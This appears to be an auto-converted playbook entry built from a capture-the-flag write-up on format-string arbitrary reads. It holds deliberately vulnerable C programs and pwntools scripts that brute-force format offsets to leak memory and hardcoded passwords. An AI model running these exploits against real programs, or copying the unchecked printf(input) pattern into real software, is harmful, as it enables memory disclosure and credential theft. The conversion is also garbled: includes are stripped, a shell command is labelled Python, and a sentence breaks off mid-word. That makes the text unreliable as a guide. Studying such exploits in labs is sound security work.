---
id: challenge-format-strings-arbitrary-read-example-62fb96
name: Format Strings - Arbitrary Read Example
description: The offset is 11 because setting several As and brute-forcing with a loop offsets from 0 to 50 found that at offset 11 and with 5 extra chars (pipes | in our case), it's possible to control a full address. I used %11$p with padding until I so that the address was all 0x4141414141414141 The format string payload is BEFORE the address because the printf stops reading at a null byte, so if we send the address and then the format string, the printf will never reach the format string as a null byte will be found before The address selected is 0x00400000 because it's where the binary starts (no PIE)
category: pwn
triggers: [format strings - arbitrary read example, format_string, unknown, format, strings, arbitrary, read, example]
tools: [python, pwntools, strings]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-c8733eba5325
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Format Strings - Arbitrary Read Example

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-c8733eba5325.json` (`TECH-9894BB95FABEBC12`)
**Source validation:** `imported`

## When to use

- Format Strings - Arbitrary Read Example
- format_string
- Unknown

## Steps

### 1. Code

Compile it with:

```bash
#include 

int main(void) {
    char buffer[30];
    
    fgets(buffer, sizeof(buffer), stdin);

    printf(buffer);
    return 0;
}
```

### 2. Code (command 2)

Compile it with:

```python
clang -o fs-read fs-read.c -Wno-format-security -no-pie
```

### 3. Exploit

The offset is 11 because setting several As and brute-forcing with a loop offsets from 0 to 50 found that at offset 11 and with 5 extra chars (pipes | in our case), it's possible to control a full address. I used %11$p with padding until I so that the address was all 0x4141414141414141 The format string payload is BEFORE the address because the printf stops reading at a null byte, so if we send the address and then the format string, the printf will never reach the format string as a null byte w

```python
from pwn import *

p = process('./fs-read')

payload = f"%11$s|||||".encode()
payload += p64(0x00400000)

p.sendline(payload)
log.info(p.clean())
```

### 4. Read passwords

Compile it with:

```bash
#include 
#include 

char bss_password[20] = "hardcodedPassBSS"; // Password in BSS

int main() {
    char stack_password[20] = "secretStackPass"; // Password in stack
    char input1[20], input2[20];

    printf("Enter first password: ");
    scanf("%19s", input1);
    
    printf("Enter second password: ");
    scanf("%19s", input2);

    // Vulnerable printf
    printf(input1);
    printf("\n");
    
    // Check both passwords
    if (strcmp(input1, stack_password) == 0 && strcmp(input2, bss_password) == 0) {
        printf("Access Granted.\n");
    } else {
        printf("Access Denied.\n");
    }

    return 0;
}
```

### 5. Read passwords (command 2)

Compile it with:

```bash
clang -o fs-read fs-read.c -Wno-format-security
```

### 6. Read from stack

The stack_password will be stored in the stack because it's a local variable, so just abusing printf to show the content of the stack is enough. This is an exploit to BF the first 100 positions to leak the passwords form the stack: In the image it's possible to see that we can leak the password from the stack in the 10th position:

```python
from pwn import *

for i in range(100):
    print(f"Try: {i}")
    payload = f"%{i}$s\na".encode()
    p = process("./fs-read")
    p.sendline(payload)
    output = p.clean()
    print(output)
    p.close()
```

**Expected:** show the content of the stack is enough.

### 7. Read data

Running the same exploit but with %p instead of %s it's possible to leak a heap address from the stack at %25$p. Moreover, comparing the leaked address (0xaaaab7030894) with the position of the password in memory in that process we can obtain the addresses difference: Now it's time to find how to control 1 address in the stack to access it from the second format string vulnerability: And it's possible to see that in the try 14 with the used passing we can control an address:

```python
from pwn import *

def leak_heap(p):
    p.sendlineafter(b"first password:", b"%5$p")
    p.recvline()
    response = p.recvline().strip()[2:] #Remove new line and "0x" prefix
    return int(response, 16)

for i in range(30):
    p = process("./fs-read")

    heap_leak_addr = leak_heap(p)
    print(f"Leaked heap: {hex(heap_leak_addr)}")

    password_addr = heap_leak_addr - 0x126a

    print(f"Try: {i}")
    payload = f"%{i}$p|||".encode()
    payload += b"AAAAAAAA"
    
    p.sendline(payload)
    output = p.clean()
    print(output.decode("utf-8"))
    p.close()
```

## Placeholders to review

`BSS`, `AAAAAAAA`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
